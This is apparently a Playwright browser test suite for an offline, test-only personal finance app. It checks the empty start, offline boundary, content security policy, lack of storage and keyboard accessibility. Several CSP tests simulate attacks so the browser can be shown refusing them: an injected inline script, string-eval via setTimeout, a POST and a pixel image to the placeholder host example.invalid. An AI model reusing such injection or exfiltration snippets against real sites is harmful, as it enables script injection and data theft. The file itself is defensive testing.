import { expect, test, type Page } from "./support/test";

/**
 * Phase 0 browser tests against the exact exported build (./out).
 * They cover: empty start (I-1), test-only warning (§3.6), offline boundary
 * (§3.1, T12), strict CSP actually enforced (§3.2), no plaintext browser
 * storage (§3.4), navigation and basic accessibility (§14.2).
 */

const ORIGIN = "http://127.0.0.1:4173";

interface Observed {
  requests: string[];
  consoleErrors: string[];
  pageErrors: string[];
}

async function observe(page: Page): Promise<Observed> {
  const observed: Observed = { requests: [], consoleErrors: [], pageErrors: [] };
  page.on("request", (req) => observed.requests.push(req.url()));
  page.on("console", (msg) => {
    if (msg.type() === "error") observed.consoleErrors.push(msg.text());
  });
  page.on("pageerror", (err) => observed.pageErrors.push(err.message));
  // Record CSP violations from inside the page.
  await page.addInitScript(() => {
    (window as unknown as { __cspViolations: string[] }).__cspViolations = [];
    document.addEventListener("securitypolicyviolation", (e) => {
      (window as unknown as { __cspViolations: string[] }).__cspViolations.push(
        `${e.violatedDirective} ${e.blockedURI}`,
      );
    });
  });
  return observed;
}

const cspViolations = (page: Page) =>
  page.evaluate(() => (window as unknown as { __cspViolations: string[] }).__cspViolations);

test.describe("empty start and release status", () => {
  test("overview starts empty, explains itself and shows the test-only warning", async ({ page }) => {
    const observed = await observe(page);
    await page.goto("/");

    await expect(page.getByRole("heading", { level: 1, name: "Overview" })).toBeVisible();
    await expect(page.locator(".purpose-note")).toBeVisible();
    await expect(page.getByTestId("empty-state")).toContainText("No workspace is open");
    await expect(page.getByTestId("empty-state")).toContainText("no example accounts");
    await expect(page.getByTestId("save-status")).toContainText("No workspace open");

    const notice = page.getByTestId("test-only-notice");
    await expect(notice).toBeVisible();
    await expect(notice).toContainText("use made-up data only");

    // No financial figures of any kind are rendered in an empty app.
    await expect(page.locator("main")).not.toContainText("£");

    expect(observed.pageErrors).toEqual([]);
    expect(observed.consoleErrors).toEqual([]);
    expect(await cspViolations(page)).toEqual([]);
  });

  test("security page shows version and TEST ONLY status with reasons", async ({ page }) => {
    await page.goto("/");
    await page.getByRole("link", { name: "Security, privacy and release information" }).click();
    await expect(page).toHaveURL(`${ORIGIN}/security/`);
    await expect(page.getByRole("heading", { level: 1 })).toHaveText("Security, privacy and release information");
    await expect(page.getByTestId("release-status")).toHaveText("No: test build, made-up data only");
    await expect(page.getByTestId("app-version")).toHaveText(/^\d+\.\d+\.\d+/);
    await expect(page.getByRole("heading", { name: "Why this build is test-only" })).toBeVisible();
  });

  test("unknown routes show a plain not-found page", async ({ page }) => {
    await page.goto("/does-not-exist/");
    await expect(page.getByRole("heading", { level: 1 })).toHaveText(/not found/i);
    await expect(page.getByRole("link", { name: "Go to the overview" })).toBeVisible();
  });
});

test.describe("offline boundary (PRD §3.1, T12)", () => {
  test("every request stays on the local origin across load and navigation", async ({ page }) => {
    const observed = await observe(page);
    await page.goto("/");
    await page.getByRole("link", { name: "Security, privacy and release information" }).click();
    await expect(page).toHaveURL(`${ORIGIN}/security/`);
    await page.getByRole("link", { name: "Overview" }).click();
    await expect(page).toHaveURL(`${ORIGIN}/`);
    await page.waitForLoadState("networkidle");

    expect(observed.requests.length).toBeGreaterThan(0);
    const external = observed.requests.filter((url) => !url.startsWith(`${ORIGIN}/`));
    expect(external).toEqual([]);
  });
});

test.describe("content security policy is enforced (PRD §3.2, OWASP A05)", () => {
  // These try to reach outside on purpose, to prove the browser refuses.
  test.use({ triesTheInternet: true });

  test("every page carries a strict policy without unsafe-inline or unsafe-eval", async ({ page }) => {
    for (const path of ["/", "/security/", "/404.html"]) {
      await page.goto(path);
      const policy = await page.locator('meta[http-equiv="Content-Security-Policy"]').getAttribute("content");
      expect(policy, path).toBeTruthy();
      expect(policy).toContain("default-src 'none'");
      expect(policy).toContain("connect-src 'self'");
      expect(policy).toContain("object-src 'none'");
      expect(policy).toContain("worker-src 'self'");
      // Compare whole source tokens: 'wasm-unsafe-eval' (Phase 3, local text
      // recognition) allows compiling WebAssembly only, never string eval of JavaScript.
      const tokens = (policy ?? "").split(/[\s;]+/);
      expect(tokens).not.toContain("'unsafe-inline'");
      expect(tokens).not.toContain("'unsafe-eval'");
      expect(tokens.filter((t) => t.includes("unsafe"))).toEqual(["'wasm-unsafe-eval'"]);
      // Scripts and workers come only from the app's own files (no blob: or data: code).
      const directive = (name: string) => (policy ?? "").split(";").map((d) => d.trim().split(/\s+/)).find((d) => d[0] === name)?.slice(1) ?? [];
      expect(directive("worker-src")).toEqual(["'self'"]);
      expect(directive("script-src").filter((t) => !t.startsWith("'sha256-"))).toEqual(["'self'", "'wasm-unsafe-eval'"]);
    }
  });

  test("an injected inline script does not run", async ({ page }) => {
    await observe(page);
    await page.goto("/");
    const ran = await page.evaluate(() => {
      const script = document.createElement("script");
      script.textContent = "window.__injected = true";
      document.body.append(script);
      return (window as unknown as { __injected?: boolean }).__injected === true;
    });
    expect(ran).toBe(false);
    expect((await cspViolations(page)).some((v) => v.startsWith("script-src"))).toBe(true);
  });

  test("string code execution (eval-style) is blocked in the page context", async ({ page }) => {
    // Code run through page.evaluate is exempt from CSP (it comes from
    // DevTools), so a direct eval() there proves nothing. A string passed to
    // setTimeout is compiled later by the page itself, under the page's own
    // policy, which is what we need to observe.
    await observe(page);
    await page.goto("/");
    await page.evaluate(() => {
      (window.setTimeout as unknown as (code: string, ms: number) => number)("window.__stringCodeRan = true", 0);
    });
    await expect
      .poll(async () => (await cspViolations(page)).some((v) => v.startsWith("script-src") && v.endsWith("eval")))
      .toBe(true);
    expect(await page.evaluate(() => (window as unknown as { __stringCodeRan?: boolean }).__stringCodeRan)).toBeUndefined();
  });

  test("a request to an external host is refused by the browser", async ({ page }) => {
    await observe(page);
    await page.goto("/");
    const outcome = await page.evaluate(async () => {
      try {
        await fetch("https://example.invalid/collect", { method: "POST", body: "x" });
        return "sent";
      } catch {
        return "blocked";
      }
    });
    expect(outcome).toBe("blocked");
    expect((await cspViolations(page)).some((v) => v.startsWith("connect-src"))).toBe(true);
  });

  test("an injected external image is blocked", async ({ page }) => {
    await observe(page);
    await page.goto("/");
    await page.evaluate(() => {
      const img = document.createElement("img");
      img.src = "https://example.invalid/pixel.gif";
      document.body.append(img);
    });
    await expect.poll(async () => (await cspViolations(page)).some((v) => v.startsWith("img-src"))).toBe(true);
  });
});

test.describe("no plaintext persistence (PRD §3.4)", () => {
  test("the app writes nothing to cookies, web storage or IndexedDB", async ({ page, context }) => {
    await page.goto("/");
    await page.getByRole("link", { name: "Security, privacy and release information" }).click();
    await page.getByRole("link", { name: "Overview" }).click();
    const storage = await page.evaluate(async () => ({
      local: window.localStorage.length,
      session: window.sessionStorage.length,
      idb: (await indexedDB.databases()).length,
    }));
    expect(storage).toEqual({ local: 0, session: 0, idb: 0 });
    expect(await context.cookies()).toEqual([]);
  });
});

test.describe("accessibility and layout basics (PRD §14.2)", () => {
  test("one h1 per page, English (UK) language and a working skip link", async ({ page }) => {
    await page.goto("/");
    await expect(page.locator("html")).toHaveAttribute("lang", "en-GB");
    await expect(page.locator("h1")).toHaveCount(1);
    await page.keyboard.press("Tab");
    const skip = page.getByRole("link", { name: "Skip to main content" });
    await expect(skip).toBeFocused();
    await page.keyboard.press("Enter");
    await expect(page).toHaveURL(/#main$/);
  });

  test("main navigation is reachable by keyboard", async ({ page }) => {
    await page.goto("/");
    await expect(page.getByTestId("display-mode")).toBeEnabled();
    await page.keyboard.press("Tab"); // skip link
    await page.keyboard.press("Tab");
    await expect(page.getByTestId("display-mode")).toBeFocused();
    await page.keyboard.press("Tab");
    await expect(page.getByRole("link", { name: "Overview" })).toBeFocused();
    await page.keyboard.press("Tab");
    await expect(page.getByRole("link", { name: "Statements & accounts" })).toBeFocused();
    await page.keyboard.press("Tab");
    await expect(page.getByRole("link", { name: "Income & spending" })).toBeFocused();
    await page.keyboard.press("Tab");
    await expect(page.getByRole("link", { name: "Cash flow" })).toBeFocused();
    await page.keyboard.press("Tab");
    await expect(page.getByRole("link", { name: "Assets & debts" })).toBeFocused();
    await page.keyboard.press("Tab");
    await expect(page.getByRole("link", { name: "Goals & plans" })).toBeFocused();
    await page.keyboard.press("Tab");
    await expect(page.getByRole("link", { name: "Pay & retirement" })).toBeFocused();
    await page.keyboard.press("Tab");
    await expect(page.getByRole("link", { name: "Compare decisions" })).toBeFocused();
    await page.keyboard.press("Tab");
    await expect(page.getByRole("link", { name: "Reconciliation" })).toBeFocused();
    await page.keyboard.press("Tab");
    await expect(page.getByRole("link", { name: "Security, privacy and release information" })).toBeFocused();
  });

  for (const width of [360, 768, 1366]) {
    test(`no horizontal overflow at ${width}px wide`, async ({ page }) => {
      await page.setViewportSize({ width, height: 800 });
      for (const path of ["/", "/accounts/", "/transactions/", "/cashflow/", "/holdings/", "/plans/", "/pay/", "/scenarios/", "/reconciliation/", "/security/"]) {
        await page.goto(path);
        const overflow = await page.evaluate(() => document.documentElement.scrollWidth - window.innerWidth);
        expect(overflow, `${path} at ${width}px`).toBeLessThanOrEqual(0);
      }
    });
  }
});
